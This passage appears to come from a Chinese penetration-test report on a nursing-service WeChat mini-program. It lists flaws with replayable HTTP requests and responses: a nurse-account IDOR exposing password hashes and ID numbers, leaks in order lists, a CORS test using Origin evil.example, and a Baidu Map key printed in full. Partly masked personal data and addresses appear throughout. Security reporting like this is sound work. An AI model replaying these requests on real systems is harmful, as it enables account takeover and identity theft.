{"result":1,"errmsg":"","data":[{"orderId":315218,"orderNumber":"JK_20261118000000031","orderPrice":30,"serviceId":141,"serviceSpecificationId":2052,"contactId":0,"serviceTitle":"限15分钟","servicePrice":30,"serviceTime":"2026-11-18 15:00","telephone":"152****6100","address":"","coordinate":"","consumablePrice":0,"prescriptionRejectStatus":0,"orderTime":"2026-11-18 15:00:18","orderStatus":7001,"payStatus":0,"payChannel":5000,"payQueryTimes":0,"valid":true,"reviewStarLevel":0,"reviewStatus":0,"userId":307193,"grabNum":0,"headNurseId":0,"nurse":{"nurseId":10828,"nurseProfessionalAuthList":[{"authId":8636,"nurseId":10828,"nurseProfessional":{"professionalId":6,"professionalName":"保险查勘员","createTime":"2021-01-21 22:29:05","updateTime":"2021-01-21 22:29:05","isValid":true},"addTime":"2021-06-01 17:43:58","updateTime":"2021-06-01 17:43:58","valid":true}],"professionalId":6,"nickName":"156****0406","password":"（已脱敏）","telephone":"156****0406","salt":"（已脱敏）","avatar":"https://file4.example.com/app_images/28.png","realname":"张**","sex":2,"idcardNo":"372***********49","idcardFront":"http://file4.example.com/1622540615976IMG_20210531_144735.jpg","idcardReverse":"http://file4.example.com/1622540624410IMG_20210531_144746.jpg","nurseCert":"http://file4.example.com/1622540633078IMG_20210531_144735.jpg","authStatus":1,"balance":0,"regTime":"2021-05-31 14:35:35","idcardUpdateTime":"2021-06-01 17:43:58","workYears":0,"station":{"stationId":5,"stationName":"东明县人民医院","telephone":"7211552","address":"东明县向阳路113号","avatar":"http://file4.example.com/app_images/defaultNurseStationAvatar.png","distinctCode":"371728","balance":0,"hosId":5,"addTime":"2019-06-10 18:33:13","updateTime":"2019-06-10 18:33:13","valid":false,"master":false,"masterId":841,"masterLevel":0,"cityCode":"371700","provinceCode":"3700","proportion":0.05,"nurseProportion":0.7,"status":1,"isCommunity":false,"threeArea":0,"outService":1,"consumables":true,"serviceSpec":0,"nurseNum":0,"nurseHeadNum":0,"orderNum":0,"complainNum":0},"headNurse":false,"status":2000,"hosId":5,"departmentId":9999,"issueDate":"2020-09-01 00:00:00","starLevel":0,"starLevelFixed":0,"loginTime":"2021-07-09 22:32:35","masterStation":false,"orderId":0,"threeArea":0,"outService":0},"hosId":5,"consumablePackId":0,"way":1,"orderConsumableItemList":[],"o（已脱敏）":[],"orderServiceSpecificationList":[],"outcallPrice":0,"trafficPrice":0,"insurancePrice":0,"curePrice":0,"specificationName":"用药指导","operatorId":0,"userName":"王**","serviceTypeId":34,"serviceDay":0,"serviceCategory":0,"city":"","cityCode":"","district":"","districtCode":"","province":"","provinceCode":"","evaluate":false,"nurseProfitPrice":5,"hospitalProfitPrice":0,"sysProfitPrice":25,"factoryPrice":0,"grabFirstNurse":0,"grabFirstStation":0,"orderPriceDifference":0,"assignHosId":0,"assignNurseId":0,"type":2,"investigationReportId":0,"accidentReportId":0,"deposit":0,"idcard":"511***********9X","idNumberImgF":"https://file4.example.com/temp/微信图片_20251021150712_15_4.jpg","extraFare":0,"masterSlaveRelationship":1,"secretStatus":0,"contactTelephone":"","contactUsername":"","havePreOut":false,"haveNurseServiceRecord":false,"showHeHeButton":false,"serviceTimeBefore":0,"chzt":0,"nurseGrabOrder":false,"nurseStationId":0,"isCanCancel":true,"showDynamicButton":false,"DynamicBloodObj":{"dynamicBloodId":0,"orderId":0,"dynamicBloodHigh":0,"dynamicBloodLow":0},"DynamicElectrocardiogramObj":{"dynamicId":0,"orderId":0},"huaAn":false,"assess":false,"assessBasicInformationId":0,"fetalHeartMonitoringRecordId":0},{"orderId":315217,"orderNumber":"JK_20261118000000030","orderPrice":30,"serviceId":141,"serviceSpecificationId":2052,"contactId":0,"serviceTitle":"限15分钟","servicePrice":30,"serviceTime":"2026-11-18 14:00","telephone":"152****6100","address":"","coordinate":"","consumablePrice":0,"prescriptionRejectStatus":0,"orderTime":"2026-11-18 14:58:11","orderStatus":7001,"payStatus":0,"payChannel":5000,"payQueryTimes":0,"valid":true,"reviewStar
```

_请求包_

```http
GET /youhu360/getOrderListByUserId?userId=307193&page=1&status=3 HTTP/1.1
Host: target4.example.com
token: （已脱敏）
x-wx-wxareportob-token: （已脱敏）
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/147/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Thu, 19 Nov 2026 07:11:00 GMT
content-type: text/plain;charset=UTF-8
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
access-control-allow-credentials: true, true
access-control-allow-origin: *, *
access-control-allow-headers: *, Authorization, Content-Type, Depth,User-Agent, X-File-Size, X-Requested-With, X-Requested-By, If-Modified-Since, X-File-Name, X-File-Type, Cache-Control, Origin, session, token, Accept,Authorization,Cache-Control,Content-Type,DNT,If-Modified-Since,Keep-Alive,Origin,User-Agent,X-Requested-With
access-control-allow-methods: GET, POST, PUT, DELETE, OPTIONS
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
x-frame-options: DENY
content-security-policy: default-src 'self'; script-src 'self' 'unsafe-inline' https://res.wx.qq.com; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; connect-src 'self' https:;
content-encoding: gzip

{"result": 1, "errmsg": "", "data": [{"orderId": 315427, "orderNumber": "JZ_20261119000324943", "orderPrice": 30.0, "serviceId": 141, "serviceSpecificationId": 2052, "contactId": 122620, "serviceTitle": "用药指导", "servicePrice": 30.0, "serviceTime": "2026-11-22 10:00", "serviceImage": "https://file4.example.com/（已脱敏）.png", "telephone": "152****6100", "address": "山东省潍坊市青州市范公亭西路1688号1", "coordinate": "118.48401,36.6891", "symptom": "", "consumablePrice": 0.0, "prescriptionRejectStatus": 0, "orderTime": "2026-11-19 14:16:36", "orderStatus": 7004, "payTime": "2026-11-19 14:17:14", "payStatus": 1, "payChannel": 5005, "payQueryTimes": 0, "payFinishTime": "2026-11-19 14:17:14", "valid": true, "reviewStarLevel": 0, "reviewStatus": 0, "userId": 307193, "grabNum": 1, "headNurseId": 28044, "nurse": {"nurseId": 65629, "nurseProfessionalAuthList": [{"authId": 54224, "nurseId": 65629, "nurseProfessional": {"professionalId": 1, "professionalName": "护师", "createTime": "2019-12-10 18:38:34", "updateTime": "2023-08-09 08:56:15", "isValid": true}, "addTime": "2024-05-27 13:17:05", "updateTime": "2024-05-27 13:17:05", "valid": true}], "professionalId": 1, "nickName": "182****6872", "password": "（已脱敏）", "telephone": "182****6872", "salt": "（已脱敏）", "avatar": "https://file4.example.com/app_images/28.png", "realname": "李**", "sex": 2, "idcardNo": "370***********22", "idcardFront": "http://file4.example.com/1716787007227IMG_20240527_131153.jpg", "idcardReverse": "http://file4.example.com/1716787016587IMG_20240527_131201.jpg", "nurseCert": "http://file4.example.com/1716787022084Image_1716786905035.jpg", "authStatus": 1, "balance": 0.7, "regTime": "2024-05-27 13:08:44", "idcardUpdateTime": "2024-05-27 13:17:05", "workYears": 0, "station": {"stationId": 745, "stationName": "阳光融和医院", "telephone": "0536-6960066", "address": "潍坊市高新区樱前街9000号", "avatar": "http://file4.example.com/app_images/defaultNurseStationAvatar.png", "distinctCode": "370705", "balance": 10053.2135, "hosId": 745, "addTime": "2019-06-10 18:33:15", "updateTime": "2019-06-10 18:33:15", "valid": true, "master": false, "masterId": 841, "masterLevel": 0, "cityCode": "370700", "provinceCode": "3700", "proportion": 0.05, "nurseProportion": 0.7, "status": 1, "isCommunity": false, "threeArea": 0, "outService": 1, "consumables": true, "serviceSpec": 0, "nurseNum": 0, "nurseHeadNum": 0, "orderNum": 0, "complainNum": 0}, "headNurse": false, "registrationId": "1507bfd3f6e9f8a48e3", "status": 2000, "hosId": 745, "appOpenId": "o（已脱敏）", "serviceOpenId": "o（已脱敏）", "unionId": "null", "departmentId": 15157, "hxId": "nurse182****6872", "issueDate": "2008-12-20 00:00:00", "starLevel": 5.0, "starLevelFixed": 0, "loginTime": "2026-11-19 10:27:08", "masterStation": false, "orderId": 0, "threeArea": 0, "outService": 0}, "hosId": 745, "consumablePackId": 0, "way": 0, "orderConsumableItemList": [], "o（已脱敏）": [], "orderServiceSpecificationList": [{"ossId": 319513, "serviceId": 141, "specificationId": 2052, "consumablePackId": 0, "consumableRefundStatus": 0, "specificationName": "用药指导", "serviceTitle": "用药指导", "professionalName": "", "consumablePrice": 0.0, "serviceDay": 0, "serviceCategory": 0, "first": true, "outcallPrice": 0.0, "trafficPrice": 0.0, "insurancePrice": 0.0, "curePrice": 30.0, "factoryPrice": 0.0, "addTime": "2026-11-19 14:16:36", "nurseProfitPrice": 21.0, "hospitalProfitPrice": 1.5, "sysProfitPrice": 7.5, "serviceTypeId": 34, "collectCost": 0.0, "pickUpStatus": 0, "showTestReportButton": false, "ifTestReport": false, "testReportList": [], "showShiErDaoButton": false, "showHeHeButton": false, "showXinDianYiButton": false}], "outcallPrice": 0.0, "trafficPrice": 0.0, "insurancePrice": 0.0, "curePrice": 30.0, "cureCollectPrice": 0.0, "specificationName": "用药指导", "operatorId": 0, "hospitalName": "", "deptName": "", "userName": "王**", "serviceTypeId": 34, "serviceDay": 0, "serviceCategory": 0, "city": "潍坊市", "cityCode": "370700", "district": "青州市", "districtCode": "370781", "province": "山东省", "provinceCode": "3700", "evaluate": false, "nurseProfitPrice": 21.0, "hospitalProfitPrice": 1.5, "sysProfitPrice": 7.5, "factoryPrice": 0.0, "grabFirstNurse": 65629, "grabFirstStation": 745, "orderPriceDifference": 0.0, "assignHosId": 0, "assignNurseId": 0, "type": 0, "investigationReportId": 0, "accidentReportId": 0, "deposit": 0.0, "deviceStatus": 0, "idcard": "511***********9X", "extraFare": 0.0, "masterSlaveRelationship": 0, "secretStatus": 0, "professionalName": "", "contactTelephone": "138****8000", "contactUsername": "测试联系人", "havePreOut": false, "haveNurseServiceRecord": false, "showHeHeButton": false, "serviceTimeBefore": 0, "chzt": 0, "nurseGrabOrder": false, "nurseStationId": 0, "isCanCancel": true, "showDynamicButton": false, "DynamicBloodObj": {"dynamicBloodId": 0, "orderId": 0, "dynamicBloodHigh": 0, "dynamicBloodLow": 0}, "DynamicElectrocardiogramObj": {"dynamicId": 0, "orderId": 0}, "huaAn": false, "assess": false, "as
```

**漏洞危害:**

全部下单用户的订单列表均携带护士口令哈希与身份证 PII，泄露面覆盖平台全体护士；MD5 加盐哈希可离线爆破还原明文口令后接管护士账号；身份证号与证件照组合可直接用于身份盗用。

**修复建议:**

订单 DTO 仅保留护士展示字段（姓名、头像、职称、星级），通过序列化白名单强制裁剪 password、salt、idcardNo、证件照 URL、balance、station 等字段；对历史版本接口统一收敛。

### 4. [高危] 护士账户详情接口垂直越权（患者 token 读取任意护士账户含口令哈希）

**漏洞描述:**

护士账户详情接口 GET /app/nurse/appNurse/info/10828（reqGetJson 基址，无 /youhu360 前缀）未做角色鉴权：普通患者 token 直接调用即返回任意护士完整账户实体，含口令哈希、盐、真实姓名、手机号、身份证号、证件照签名 URL、authStatus、站点信息。nurseId 为顺序自增整数，可遍历拖库。

**漏洞复现:**

用患者 token GET https://target4.example.com/app/nurse/appNurse/info/10828 → HTTP 200，响应 code=200 data 为完整护士实体：password=（已脱敏）、salt=（已脱敏）、realname=张**、telephone=156****0406、idcardNo=372***********49、证件照签名 URL、站点配置——垂直越权确认。

_请求包_

```http
GET /app/nurse/appNurse/info/10828 HTTP/1.1
Host: target4.example.com
token: （已脱敏）
x-wx-wxareportob-token: （已脱敏）
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/147/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Thu, 19 Nov 2026 04:43:06 GMT
content-type: application/json
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
access-control-allow-credentials: true
access-control-allow-origin: *
access-control-allow-headers: *, Authorization, Content-Type, Depth,User-Agent, X-File-Size, X-Requested-With, X-Requested-By, If-Modified-Since, X-File-Name, X-File-Type, Cache-Control, Origin, session, token
content-encoding: br

{"code": 200, "data": {"nurseId": 10828, "telephone": "156****0406", "status": 2000, "professionalId": 6, "password": "（已脱敏）", "salt": "（已脱敏）", "nickname": "156****0406", "avatar": "https://file4.example.com/app_images/28.png?e=1795149786&token=（已脱敏）:c4G8JlVnbP1cL633EtqKzUKXjV4=", "realname": "张**", "sex": 2, "birthday": null, "healthStatus": null, "address": null, "headPortrait": null, "idcardNo": "372***********49", "idcardFront": "https://file4.example.com/1622540615976IMG_20210531_144735.jpg?e=1795149786&token=（已脱敏）:WaZzA6A_-aMkHUUyIhmLEIRmLTo=", "idcardReverse": "https://file4.example.com/1622540624410IMG_20210531_144746.jpg?e=1795149786&token=（已脱敏）:6GWB5pnE3ldwIAvtqqQ4N55LFjw=", "nurseCert": "https://file4.example.com/1622540633078IMG_20210531_144735.jpg?e=1795149786&token=（已脱敏）:7SrFKpRkvWGnbrCyevP-oQYQZJo=", "authStatus": 1, "balance": 0.0, "idleTimeStart": null, "idleTimeEnd": null, "regTime": "2021-05-31 14:35:35", "idcardUpdateTime": "2021-06-01 17:43:58", "authTime": null, "stationId": 5, "isHeadNurse": false, "registrationId": null, "nation": null, "nationality": null, "nurseCertNo": null, "nurseCertStartTime": null, "nurseCertEndTime": null, "hosId": 5, "appOpenId": null, "serviceOpenId": null, "wechatNickname": null, "workYears": 0, "authRejectCause": null, "unionId": null, "departmentId": 9999, "specialAccount": null, "alipayUserId": null, "hxId": null, "issueDate": "2020-09-01", "starLevel": 0.0, "starLevelFixed": 0, "loginTime": "2021-07-09 22:32:35", "signature": null, "popularizerStatus": null, "popularizerTime": null, "popularizerNurseId": null, "popularizerStationId": null, "departName": null, "searchParam": null, "cityCode": null, "distinctCode": null, "type": null, "orderId": null, "provinceCode": null, "hospitalName": null, "nurseIds": null, "hosIds": null, "headNurse": null, "agentAuth": null, "masterStation": false, "verifyCode": null, "appNurseDepartmentBean": null, "serviceCity": null, "area": null, "professionalName": null, "professionalIds": null, "professionalType": null, "authCode": null, "price": 0.0, "stationName": null, "station": {"stationId": 5, "stationName": "东明县人民医院", "telephone": "7211552", "address": "东明县向阳路113号", "avatar": "https://file4.example.com/%2Fapp_images/defaultNurseStationAvatar.png?e=1795149786&token=（已脱敏）:eBZRMj8NZZkAL9fnV_EyFuHaN0o=", "balance": 0.0, "distinctCode": "371728", "hosId": 5, "addTime": "2019-06-10 18:33:13", "updateTime": "2019-06-10 18:33:13", "isValid": false, "master": false, "masterId": 841, "masterLevel": 0, "cityCode": "371700", "provinceCode": "3700", "proportion": 0.05, "nurseProportion": 0.7, "nurseStationHead": null, "status": 1, "isCommunity": false, "aliasOne": null, "aliasTwo": null, "aliasThree": null, "contacts": null, "license": null, "examine": 1, "threeArea": 0, "outService": 1, "consumables": true, "serviceSpec": 0, "ifChoice": null, "serviceArea": null, "areaList": null, "serviceProvince": null, "serviceProvinceCode": null, "serviceCity": null, "serviceCityCode": null}, "nurseDepartName": null, "nurseDepartment": null, "threeArea": 0, "outService": 0, "areaList": null, "popularizedCount": null, "lastUploadedNurseId": null}, "message": "成功"}
```

_请求包_

```http
GET /app/nurse/appNurse/info/10828 HTTP/1.1
Host: target4.example.com
token: （已脱敏）
x-wx-wxareportob-token: （已脱敏）
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/147/page-frame.html
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Thu, 19 Nov 2026 06:27:42 GMT
content-type: application/json
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
access-control-allow-credentials: true
access-control-allow-origin: *
access-control-allow-headers: *, Authorization, Content-Type, Depth,User-Agent, X-File-Size, X-Requested-With, X-Requested-By, If-Modified-Since, X-File-Name, X-File-Type, Cache-Control, Origin, session, token
content-encoding: br

{"code": 200, "data": {"nurseId": 10828, "telephone": "156****0406", "status": 2000, "professionalId": 6, "password": "（已脱敏）", "salt": "（已脱敏）", "nickname": "156****0406", "avatar": "https://file4.example.com/app_images/28.png?e=1795156062&token=（已脱敏）:XAS9BrmIFuqv9meYgIxDsAZ4VLg=", "realname": "张**", "sex": 2, "birthday": null, "healthStatus": null, "address": null, "headPortrait": null, "idcardNo": "372***********49", "idcardFront": "https://file4.example.com/1622540615976IMG_20210531_144735.jpg?e=1795156062&token=（已脱敏）:NkQMJttmXj162PgpUYrPibyKBI8=", "idcardReverse": "https://file4.example.com/1622540624410IMG_20210531_144746.jpg?e=1795156062&token=（已脱敏）:hNRX8MjzdXYKthT7uSiXtQXsQyg=", "nurseCert": "https://file4.example.com/1622540633078IMG_20210531_144735.jpg?e=1795156062&token=（已脱敏）:DkW_jy1uvsaUs-Dj0nnz9kookRw=", "authStatus": 1, "balance": 0.0, "idleTimeStart": null, "idleTimeEnd": null, "regTime": "2021-05-31 14:35:35", "idcardUpdateTime": "2021-06-01 17:43:58", "authTime": null, "stationId": 5, "isHeadNurse": false, "registrationId": null, "nation": null, "nationality": null, "nurseCertNo": null, "nurseCertStartTime": null, "nurseCertEndTime": null, "hosId": 5, "appOpenId": null, "serviceOpenId": null, "wechatNickname": null, "workYears": 0, "authRejectCause": null, "unionId": null, "departmentId": 9999, "specialAccount": null, "alipayUserId": null, "hxId": null, "issueDate": "2020-09-01", "starLevel": 0.0, "starLevelFixed": 0, "loginTime": "2021-07-09 22:32:35", "signature": null, "popularizerStatus": null, "popularizerTime": null, "popularizerNurseId": null, "popularizerStationId": null, "departName": null, "searchParam": null, "cityCode": null, "distinctCode": null, "type": null, "orderId": null, "provinceCode": null, "hospitalName": null, "nurseIds": null, "hosIds": null, "headNurse": null, "agentAuth": null, "masterStation": false, "verifyCode": null, "appNurseDepartmentBean": null, "serviceCity": null, "area": null, "professionalName": null, "professionalIds": null, "professionalType": null, "authCode": null, "price": 0.0, "stationName": null, "station": {"stationId": 5, "stationName": "东明县人民医院", "telephone": "7211552", "address": "东明县向阳路113号", "avatar": "https://file4.example.com/%2Fapp_images/defaultNurseStationAvatar.png?e=1795156062&token=（已脱敏）:x1eb0Tr1aTBcQ2QJA3AJmVvTPmQ=", "balance": 0.0, "distinctCode": "371728", "hosId": 5, "addTime": "2019-06-10 18:33:13", "updateTime": "2019-06-10 18:33:13", "isValid": false, "master": false, "masterId": 841, "masterLevel": 0, "cityCode": "371700", "provinceCode": "3700", "proportion": 0.05, "nurseProportion": 0.7, "nurseStationHead": null, "status": 1, "isCommunity": false, "aliasOne": null, "aliasTwo": null, "aliasThree": null, "contacts": null, "license": null, "examine": 1, "threeArea": 0, "outService": 1, "consumables": true, "serviceSpec": 0, "ifChoice": null, "serviceArea": null, "areaList": null, "serviceProvince": null, "serviceProvinceCode": null, "serviceCity": null, "serviceCityCode": null}, "nurseDepartName": null, "nurseDepartment": null, "threeArea": 0, "outService": 0, "areaList": null, "popularizedCount": null, "lastUploadedNurseId": null}, "message": "成功"}
```

**漏洞危害:**

患者角色可批量遍历 nurseId 获取全平台护士口令哈希、身份证号与证件照，可离线爆破口令接管护士账号；护士账号含接单、分成、提现能力；身份证 PII 泄露可支撑精准诈骗。

**修复建议:**

该接口纳入角色鉴权：仅护士本人或管理端角色可读取完整实体；公共展示场景单独提供裁剪后的只读 DTO；对 nurseId 遍历行为加风控限流。

### 5. [中危] API 域 CORS 配置缺陷（任意 Origin 反射 + 允许携带凭证 + 重复响应头）

**漏洞描述:**

API 域 CORS 配置存在双重重复响应头：access-control-allow-origin 值为「*, *」、access-control-allow-credentials 值为「true, true」，等价于对任意 Origin 反射允许且允许携带凭证；allow-headers 白名单含 token、session 自定义鉴权头，allow-methods 含全量方法。携带恶意 Origin 头实测返回完整业务数据响应体——任意源跨域读证实。

**漏洞复现:**

GET https://target4.example.com/youhu360/getBannerListForUser 请求头携带 Origin=https://evil.example → 200 响应头含 access-control-allow-origin「*, *」与 access-control-allow-credentials「true, true」双重重复头，且返回完整业务数据（8 条轮播）——任意源跨域读证实。

_请求包_

```http
GET /youhu360/getBannerListForUser HTTP/1.1
Host: target4.example.com
token: （已脱敏）
x-wx-wxareportob-token: （已脱敏）
User-Agent: Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/132.0.0.0 Safari/537.36 MicroMessenger/7.0.20.1781(0x6700143B) NetType/WIFI MiniProgramEnv/Windows WindowsWechat/WMPF WindowsWechat(0x63090a13) UnifiedPCWindowsWechat(0xf2541a35) XWEB/19977
Referer: https://servicewechat.com/wxXXXXXXXXXXXXXXXX/147/page-frame.html
Origin: https://evil.example
```

_响应包（漏洞证据）_

```http
HTTP/1.1 200
date: Thu, 19 Nov 2026 07:42:53 GMT
content-type: application/json
transfer-encoding: chunked
connection: keep-alive
vary: Accept-Encoding
access-control-allow-credentials: true, true
access-control-allow-origin: *, *
access-control-allow-headers: *, Authorization, Content-Type, Depth,User-Agent, X-File-Size, X-Requested-With, X-Requested-By, If-Modified-Since, X-File-Name, X-File-Type, Cache-Control, Origin, session, token, Accept,Authorization,Cache-Control,Content-Type,DNT,If-Modified-Since,Keep-Alive,Origin,User-Agent,X-Requested-With
access-control-allow-methods: GET, POST, PUT, DELETE, OPTIONS
x-content-type-options: nosniff
x-xss-protection: 1; mode=block
x-frame-options: DENY
content-security-policy: default-src 'self'; script-src 'self' 'unsafe-inline' https://res.wx.qq.com; style-src 'self' 'unsafe-inline'; img-src 'self' data: https:; connect-src 'self' https:;
content-encoding: br

{"result": 1, "code": 200, "errmsg": "Success", "message": "Success", "data": [{"bannerId": 4, "imageURL": "https://file4.example.com/f2a24b7c-5696-44a5-9d9c-2566734bc574.png?e=1795160573&token=（已脱敏）:EhLetbT5b8vGwgqSbc14Mly_2dY=", "bannerType": 1001, "showType": 0, "extra": "", "hosId": 0, "addTime": "2019-06-11 10:52:48", "updateTime": "2020-12-10 14:00:01", "valid": true}, {"bannerId": 13, "imageURL": "https://file4.example.com/8035295d-4d80-4022-ba25-6de2a16b3fad.png?e=1795160573&token=（已脱敏）:o（已脱敏）=", "bannerType": 1001, "showType": 0, "extra": "", "hosId": 0, "addTime": "2019-06-11 18:07:27", "updateTime": "2020-12-10 13:58:13", "valid": true}, {"bannerId": 14, "imageURL": "https://file4.example.com/8f19ce39-6dc8-4e69-8f61-1cfe7f129741.png?e=1795160573&token=（已脱敏）:DXXQaPivdUdeyLDmZY249EOMDUE=", "bannerType": 1001, "showType": 0, "extra": "", "hosId": 0, "addTime": "2019-06-26 15:40:56", "updateTime": "2020-12-10 13:57:18", "valid": true}, {"bannerId": 15, "imageURL": "https://file4.example.com/a8d8f81f-09cf-4b90-bc14-e57d3f87d01d.png?e=1795160573&token=（已脱敏）:BG9q57MPxtTLsw_EisdrzkY3cM0=", "bannerType": 1001, "showType": 0, "extra": "", "hosId": 0, "addTime": "2019-06-26 15:41:09", "updateTime": "2020-12-10 13:57:08", "valid": true}, {"bannerId": 16, "imageURL": "https://file4.example.com/45a37ee1-3b7c-4710-aae1-2f5de46d3b64.png?e=1795160573&token=（已脱敏）:k_hb1m0AwGikTFJGvS_Lb0o0zCE=", "bannerType": 1001, "showType": 0, "extra": "", "hosId": 0, "addTime": "2019-06-26 15:44:55", "updateTime": "2020-12-10 13:56:39", "valid": true}, {"bannerId": 18, "imageURL": "https://file4.example.com/863d1422-de0f-4045-ae87-0057f14c7ae2.png?e=1795160573&token=（已脱敏）:9Q22ay1qltQxW-sedCnjm7DFRNo=", "bannerType": 1001, "showType": 0, "extra": "", "hosId": 0, "addTime": "2019-12-27 18:32:05", "updateTime": "2020-12-10 13:56:16", "valid": true}, {"bannerId": 1, "imageURL": "https://file4.example.com/e4d74803-50c1-417c-8edc-ad54ad3edb47.png?e=1795160573&token=（已脱敏）:wEcQ9Lw66EUDeMRjb0YT1Rpk6Yc=", "bannerType": 1001, "showType": 0, "extra": "", "hosId": 0, "addTime": "2020-01-21 12:44:13", "updateTime": "2020-12-10 13:56:02", "valid": true}, {"bannerId": 60, "imageURL": "https://file4.example.com/UY7bToAz4l-JRYyF-EZH8A-L3YY7-9iDRR1NZ9o1793948907000.png?e=1795160573&token=（已脱敏）:MKI86n-0xA_f9CQm6EoL1XJQmpU=", "bannerType": 1001, "showType": 0, "extra": "", "hosId": 0, "addTime": "2026-11-06 15:08:37", "valid": true}]}
```

**漏洞危害:**

恶意站点可携带受害者凭证跨域读取 API 响应（含订单、患者 PII），形成跨域读类攻击面；配置本身表明 CORS 策略未受管控。

**修复建议:**

CORS 改为固定 Origin 白名单，移除重复头与通配符；credentials 模式下禁止 allow-origin 通配；网关层统一收敛并加回归测试。

### 6. [低危] 反编译产物硬编码第三方密钥与七牛上传凭证链（百度地图 AK、upToken 持久化等）

**漏洞描述:**

反编译产物中存在多处硬编码第三方密钥与源码级七牛上传凭证链：百度地图 AK 明文参与地图请求 URL 拼接；七牛上传凭证由 App.onLaunch 调用 file/getUpToken 获取后缓存 storage.upToken（get_storage 实测命中完整值），qiniuUploader 模块配置上传域；另有 22 处疑似密钥串散布于压缩 bundle。upToken 为短时效凭证，有效窗口内可持其直传任意文件至业务 bucket。

**漏洞复现:**

解包小程序包后检索反编译产物命中硬编码 AK 与七牛凭证链（静态证据，无网络数据包）；storage.upToken 经 get_storage 运行时读取确认。

**敏感信息位置:**

| 所在文件 | 敏感内容 |
|---|---|
| page/app-service.js:1868 | 百度地图 AK: VFMrEZ9uAeZuiDtcNYMXhwS32w46EN72（请求 https://api.map.baidu.com/geocoder/v2/?ak=VFMrEZ9uAeZuiDtcNYMXhwS32w46EN72... 用于地理编码） |
| app-service.js:271 | qiniuUploader 配置模块：var n={qiniuRegion:"",qiniuBucketURLPrefix:"",qiniuUploadToken:"",...}，上传域硬编码 https://up-z1.qiniup.com |
| app-service.js:283 | App onLaunch 七牛凭证链：this.func.reqPostJson("file/getUpToken",{},(functi... ——启动即获取七牛上传凭证并缓存 storage.upToken（get_storage 实测命中 upToken=（已脱敏）:5Q2lpbOoOxLCN2QMMSss9kMykZM=:eyJzY29wZSI6Inpnanp5aCIsImRlYWRsaW5lIjoxNzk1MDY0ODYwfQ==） |
| app-wxss.js:318 | 疑似密钥串 AKIAsgACwAAISMDBxUjE（22 项密钥规则命中之一，散布于压缩 bundle，需结合上下文确认用途） |
| app-service.js:249 | 疑似密钥串 ASiAE7U5k3hJBFcldblz（app-service.js 主 bundle 内命中） |

**漏洞危害:**

百度地图 AK 被盗用导致配额被恶意消耗、产生账单损失；upToken 有效窗口内可被提取利用直传任意文件至业务 bucket；其余密钥串若为有效 AK/SK 可被用于第三方服务盗用。

**修复建议:**

为百度地图 AK 配置域名/Referer 白名单并评估轮换；upToken 改为按次短时效签发并绑定上传路径前缀，不落本地存储；逐一确认其余 22 处密钥串用途，有效密钥全部轮换并移出客户端代码。

### 7. [低危] 客户端敏感数据本地持久化与凭据残留（OpenID、身份证照片 URL、UnionID、失效旧 token）

**漏洞描述:**

客户端将高敏个人信息与凭据持久化到本地存储且会话轮换后不清理：homePage 登录函数将 token、openId、realName、idcardNo、证件照 URL 等写入 storage；get_storage 运行时实测残留旧凭据（OpenID、身份证照片 URL、UnionID、旧 token）。其中旧 token 经协议层实测已失效（携带请求业务接口返回 code=2001 用户未登录），属轮换后未清理残留，有效性排除；OpenID 与身份证照片 URL 在响应中泄露并被客户端明文缓存，正是 userLogin 账号接管漏洞所需的核心凭据（本报告第 2 条漏洞），二者组合风险显著。

**漏洞复现:**

get_storage 枚举本地缓存命中 openId/iCardImg/unionid/token 四个敏感 key；源码审计定位 homePage 登录函数的持久化写入点（静态+运行时证据，无独立网络数据包）。

**敏感信息位置:**

| 所在文件 | 敏感内容 |
|---|---|
| app-service.js:16538 | homePage 登录函数持久化高敏字段：wx.setStorageSync("realName",t.data.realname),wx.setStorageSync("idcardNo",t.data.idcardNo),wx.setStorageSync("idcardFront",t.data.idcardFront),wx.setStorageSync("token",t.data.token),wx.setStorageSync("openId",t.data.openId) ——会话轮换后 storage 实测残留 openId=o（已脱敏） |

**漏洞危害:**

OpenID 明文缓存与身份证照片 URL、UnionID 属个人信息残留，设备或缓存导出时泄露隐私并可辅助账号关联；OpenID 缓存恰为 userLogin 账号接管漏洞所需核心凭据（第 2 条漏洞），组合风险显著；旧 token 残留已失效不构成当前可利用凭据。

**修复建议:**

退出登录/会话轮换时清理本地敏感缓存；证件照等高敏个人信息避免明文落本地存储；第三方域身份证照片 URL 待验证有效性与可达性后决定是否轮换。

## 测试覆盖度

- 功能点总数: 383
- 测试闭环: 10/383
- **未闭环: 373 个**

| 功能点 | 关联接口 | 状态 | 测试动作数 |
|---|---|---|---|
| CORS 配置缺陷（任意Origin+凭证） | target4.example.com/youhu360/ | 已确认漏洞 | 2 |
